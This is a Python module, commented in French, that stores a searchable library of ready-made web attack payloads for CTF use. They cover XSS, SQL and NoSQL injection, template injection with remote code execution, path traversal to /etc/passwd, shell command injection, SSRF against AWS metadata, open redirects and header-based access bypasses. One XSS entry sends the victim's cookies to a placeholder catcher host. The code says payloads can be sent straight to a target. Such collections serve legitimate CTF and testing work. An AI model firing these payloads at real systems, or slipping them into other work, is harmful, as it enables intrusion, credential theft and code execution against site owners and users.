"""Bibliothèque de payloads prêts à l'emploi, classés par type de faille.
Objectif : en CTF le temps est compté, on ne veut PAS réécrire de mémoire un
payload XSS ou SSTI. On choisit dans la liste, on copie, ou on l'envoie direct
sur la cible active (le {PAYLOAD} du gabarit est remplacé par la valeur).

Chaque entrée : value (le payload), note (quand/pourquoi), et tags pour la
recherche. Données statiques, aucun binaire requis."""
from __future__ import annotations

LIBRARY: dict[str, dict] = {
    "xss": {
        "label": "XSS (injection de script)",
        "when": "La valeur ressort dans la page HTML. Teste d'abord les basiques, puis un contournement si c'est filtré.",
        "payloads": [
            {"value": "<script>alert(1)</script>", "note": "le classique, marche si rien n'est filtré"},
            {"value": "\"><img src=x onerror=alert(1)>", "note": "sort d'un attribut (value=\"...\")"},
            {"value": "'><svg onload=alert(1)>", "note": "sort d'un attribut en guillemet simple"},
            {"value": "<svg/onload=alert(1)>", "note": "sans espace, contourne certains filtres"},
            {"value": "javascript:alert(1)", "note": "dans un href/src (ex: lien, redirection)"},
            {"value": "<img src=x onerror=alert(document.domain)>", "note": "prouve le domaine, utile en stocke"},
            {"value": "\"><script>new Image().src='//VOTRE-CATCHER/?c='+document.cookie</script>", "note": "vol de cookie : remplace VOTRE-CATCHER par ton catcher"},
        ],
    },
    "sqli": {
        "label": "SQLi (injection SQL)",
        "when": "Parametre utilise dans une requete SQL. Auth bypass pour un login, UNION/erreur pour extraire.",
        "payloads": [
            {"value": "' OR '1'='1", "note": "bypass d'authentification basique"},
            {"value": "' OR 1=1-- -", "note": "bypass + commentaire (note l'espace apres --)"},
            {"value": "admin'-- -", "note": "login en tant qu'admin sans mot de passe"},
            {"value": "' OR '1'='1'#", "note": "commentaire MySQL avec #"},
            {"value": "') OR ('1'='1", "note": "quand le parametre est entre parentheses"},
            {"value": "' UNION SELECT NULL-- -", "note": "debut d'extraction UNION : ajoute des NULL jusqu'a ne plus avoir d'erreur"},
            {"value": "' UNION SELECT username,password FROM users-- -", "note": "extraction classique (adapte les noms)"},
            {"value": "1' AND SLEEP(5)-- -", "note": "aveugle time-based MySQL (reponse lente = vulnerable)"},
        ],
    },
    "ssti": {
        "label": "SSTI (injection de template)",
        "when": "La valeur est rendue par un moteur de template serveur. {{7*7}} qui donne 49 = vulnerable.",
        "payloads": [
            {"value": "{{7*7}}", "note": "Jinja2/Twig : affiche 49 si evalue"},
            {"value": "${7*7}", "note": "FreeMarker/JSP/Thymeleaf"},
            {"value": "#{7*7}", "note": "Ruby ERB-like / Thymeleaf"},
            {"value": "<%= 7*7 %>", "note": "ERB (Ruby), EJS"},
            {"value": "{{config}}", "note": "Flask/Jinja2 : dump la config (secrets)"},
            {"value": "{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read()}}", "note": "Jinja2 RCE direct"},
            {"value": "${T(java.lang.Runtime).getRuntime().exec('id')}", "note": "Spring/SpEL RCE"},
        ],
    },
    "lfi": {
        "label": "LFI / traversee de repertoire",
        "when": "Parametre qui charge un fichier (page=, file=, include=). Vise /etc/passwd ou le code source.",
        "payloads": [
            {"value": "../../../../etc/passwd", "note": "le classique Linux"},
            {"value": "....//....//....//....//etc/passwd", "note": "contourne un filtre qui retire '../' une fois"},
            {"value": "../../../../etc/passwd%00", "note": "null byte (vieux PHP) pour couper une extension ajoutee"},
            {"value": "php://filter/convert.base64-encode/resource=index.php", "note": "lit le code source PHP en base64 (decode ensuite)"},
            {"value": "/proc/self/environ", "note": "variables d'env, parfois RCE via User-Agent"},
            {"value": "..\\..\\..\\..\\windows\\win.ini", "note": "cible Windows"},
        ],
    },
    "cmdi": {
        "label": "Injection de commande",
        "when": "Parametre passe a une commande shell (ping, conversion, etc.). Enchaine ta commande.",
        "payloads": [
            {"value": "; id", "note": "separateur de commande Unix"},
            {"value": "| id", "note": "pipe : marche meme si la 1re commande echoue"},
            {"value": "|| id", "note": "execute si la 1re commande echoue"},
            {"value": "&& id", "note": "execute si la 1re reussit"},
            {"value": "$(id)", "note": "substitution de commande"},
            {"value": "`id`", "note": "substitution backtick (ancienne syntaxe)"},
            {"value": "; sleep 5", "note": "aveugle time-based : reponse lente = vulnerable"},
        ],
    },
    "nosqli": {
        "label": "NoSQLi (MongoDB & co)",
        "when": "Login ou filtre sur une base NoSQL. En JSON ou en parametres param[$ne]=.",
        "payloads": [
            {"value": "{\"$ne\": null}", "note": "en JSON : 'different de null', bypass de login"},
            {"value": "{\"$gt\": \"\"}", "note": "'plus grand que vide' : vrai pour tout"},
            {"value": "username[$ne]=1&password[$ne]=1", "note": "en form-urlencoded (Express/mongoose)"},
            {"value": "admin'||'1'=='1", "note": "injection dans un $where JavaScript"},
        ],
    },
    "ssrf": {
        "label": "SSRF (requete cote serveur)",
        "when": "Parametre qui fait charger une URL par le serveur (url=, img=, webhook=). Vise l'interne.",
        "payloads": [
            {"value": "http://127.0.0.1/", "note": "boucle locale"},
            {"value": "http://169.254.169.254/latest/meta-data/", "note": "metadonnees AWS (souvent des creds)"},
            {"value": "file:///etc/passwd", "note": "lecture de fichier si file:// autorise"},
            {"value": "http://127.0.0.1:80@evil.com", "note": "confusion d'auth pour contourner un filtre d'hote"},
            {"value": "http://0177.0.0.1/", "note": "127.0.0.1 en octal, contourne une blacklist"},
        ],
    },
    "redirect": {
        "label": "Open redirect",
        "when": "Parametre de redirection (next=, url=, redirect=). Pour prouver une redirection non controlee.",
        "payloads": [
            {"value": "//evil.com", "note": "double slash : le navigateur part sur evil.com"},
            {"value": "https://evil.com", "note": "URL absolue directe"},
            {"value": "/\\evil.com", "note": "slash+antislash, contourne certains filtres"},
        ],
    },
    "auth_headers": {
        "label": "Contournement par en-tetes",
        "when": "Page 403 / reservee admin / filtree par IP. A mettre en en-tetes de requete.",
        "payloads": [
            {"value": "X-Forwarded-For: 127.0.0.1", "note": "fait croire a une requete locale"},
            {"value": "X-Original-URL: /admin", "note": "acces a une URL interdite (rewrite)"},
            {"value": "X-Custom-IP-Authorization: 127.0.0.1", "note": "en-tete maison frequent"},
            {"value": "Referer: http://localhost/admin", "note": "contourne une verif de provenance"},
        ],
    },
}


def get_library(query: str = "") -> dict:
    q = (query or "").strip().lower()
    out = {}
    for key, cat in LIBRARY.items():
        if not q:
            out[key] = cat
            continue
        if q in key or q in cat["label"].lower() or q in cat["when"].lower():
            out[key] = cat
            continue
        filtered = [p for p in cat["payloads"]
                    if q in p["value"].lower() or q in p["note"].lower()]
        if filtered:
            out[key] = {**cat, "payloads": filtered}
    return {"categories": out, "count": sum(len(c["payloads"]) for c in out.values())}
